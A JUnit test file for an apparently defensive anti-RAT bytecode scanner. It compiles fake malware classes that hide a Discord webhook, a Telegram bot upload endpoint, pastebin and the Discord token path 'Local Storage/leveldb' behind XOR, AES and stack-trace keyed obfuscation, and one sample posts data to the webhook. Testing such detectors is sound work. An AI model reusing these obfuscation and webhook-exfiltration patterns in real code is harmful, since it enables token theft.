package de.antirat;

import de.antirat.emu.Emulator;
import org.junit.jupiter.api.Test;

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Base64;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.stream.Stream;

import static org.junit.jupiter.api.Assertions.assertTrue;

class EmulatorTest {

    private static Set<String> recovered(Path classes) throws Exception {
        Emulator e = new Emulator();
        try (Stream<Path> s = Files.walk(classes)) {
            for (Path p : s.filter(x -> x.toString().endsWith(".class")).toList()) e.addClass(Files.readAllBytes(p), Set.of());
        }
        Set<String> all = new HashSet<>();
        e.run(5_000_000, 5000).values().forEach(all::addAll);
        return all;
    }

    @Test
    void decryptsXorAesStackTraceAndStringPools() throws Exception {
        String hook = "https://discord.com/api/webhooks/1/abcdefghijklmnopqrstuvwxyz";
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec("0123456789abcdef".getBytes(), "AES"));
        String aes = Base64.getEncoder().encodeToString(c.doFinal("api.telegram.org/bot1:x/sendDocument".getBytes()));
        int stackKey = "rat.Stack".hashCode() & 0x7f;
        Path out = TestCompiler.compile(Map.of(
                "rat/Xor.java", "package rat; public class Xor { static String d(String s, int k) { char[] c = s.toCharArray();"
                        + " for (int i = 0; i < c.length; i++) c[i] ^= k; return new String(c); }"
                        + " public static void send(String t) throws Exception { new java.net.URL(d(\"" + TestCompiler.xor(hook, 42) + "\", 42)).openConnection(); } }",
                "rat/Aes.java", "package rat; import javax.crypto.*; import javax.crypto.spec.*; public class Aes {"
                        + " static final String T = dec(\"" + aes + "\");"
                        + " static String dec(String b) { try { Cipher c = Cipher.getInstance(\"AES/ECB/PKCS5Padding\");"
                        + " c.init(2, new SecretKeySpec(\"0123456789abcdef\".getBytes(), \"AES\"));"
                        + " return new String(c.doFinal(java.util.Base64.getDecoder().decode(b))); } catch (Exception e) { return null; } } }",
                "rat/Stack.java", "package rat; public class Stack { static String k(String s) {"
                        + " int key = Thread.currentThread().getStackTrace()[2].getClassName().hashCode() & 0x7f;"
                        + " StringBuilder b = new StringBuilder(); for (int i = 0; i < s.length(); i++) b.append((char) (s.charAt(i) ^ key));"
                        + " return b.toString(); } public Object run(int mode) { if (mode > 2) return null; return k(\""
                        + TestCompiler.xor("Local Storage/leveldb", stackKey) + "\"); } }",
                "rat/Pool.java", "package rat; public class Pool { static final String[] P; static { P = new String[1];"
                        + " byte[] b = {112,97,115,116,101,98,105,110,46,99,111,109}; P[0] = new String(b); } }"));
        Set<String> found = recovered(out);
        assertTrue(found.contains(hook), "XOR: " + found);
        assertTrue(found.contains("api.telegram.org/bot1:x/sendDocument"), "AES: " + found);
        assertTrue(found.contains("Local Storage/leveldb"), "stack trace key + branch on unknown parameter: " + found);
        assertTrue(found.contains("pastebin.com"), "string pool: " + found);
    }

    @Test
    void obfuscatedRatIsFoundByTheScanner() throws Exception {
        String hook = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789-_AbCdEfGhIjKlMnOpQrStUvWxYz01";
        Path out = TestCompiler.compile(Map.of("rat/R.java", "package rat; public class R {"
                + " static String d(String s, int k) { char[] c = s.toCharArray(); for (int i = 0; i < c.length; i++) c[i] ^= k; return new String(c); }"
                + " public static void a(String t) throws Exception { var c = new java.net.URL(d(\"" + TestCompiler.xor(hook, 13) + "\", 13)).openConnection();"
                + " c.setDoOutput(true); c.getOutputStream().write(t.getBytes()); }"
                + " static final String X = d(\"" + TestCompiler.xor("Local Storage/leveldb", 13) + "\", 13); }"));
        ScanEngine.Result r = ScanEngine.scanRoots(List.of(out));
        assertTrue(r.webhooks.contains(hook), "webhook recovered: " + r.webhooks);
        assertTrue(r.findings.stream().anyMatch(f -> f.contains("[hidden]")), "decrypted findings: " + r.findings);
        assertTrue(r.score >= 20, "score " + r.score + " " + r.findings);
    }

    @Test
    void stopsWithinBudget() throws Exception {
        Path out = TestCompiler.compile(Map.of("x/Loop.java",
                "package x; public class Loop { static int n; static { while (n != -5) { n++; } } public static void spin() { for (;;) n++; } }"));
        long t = System.nanoTime();
        recovered(out);
        assertTrue((System.nanoTime() - t) / 1_000_000 < 3000, "endless loops are cut off");
    }
}
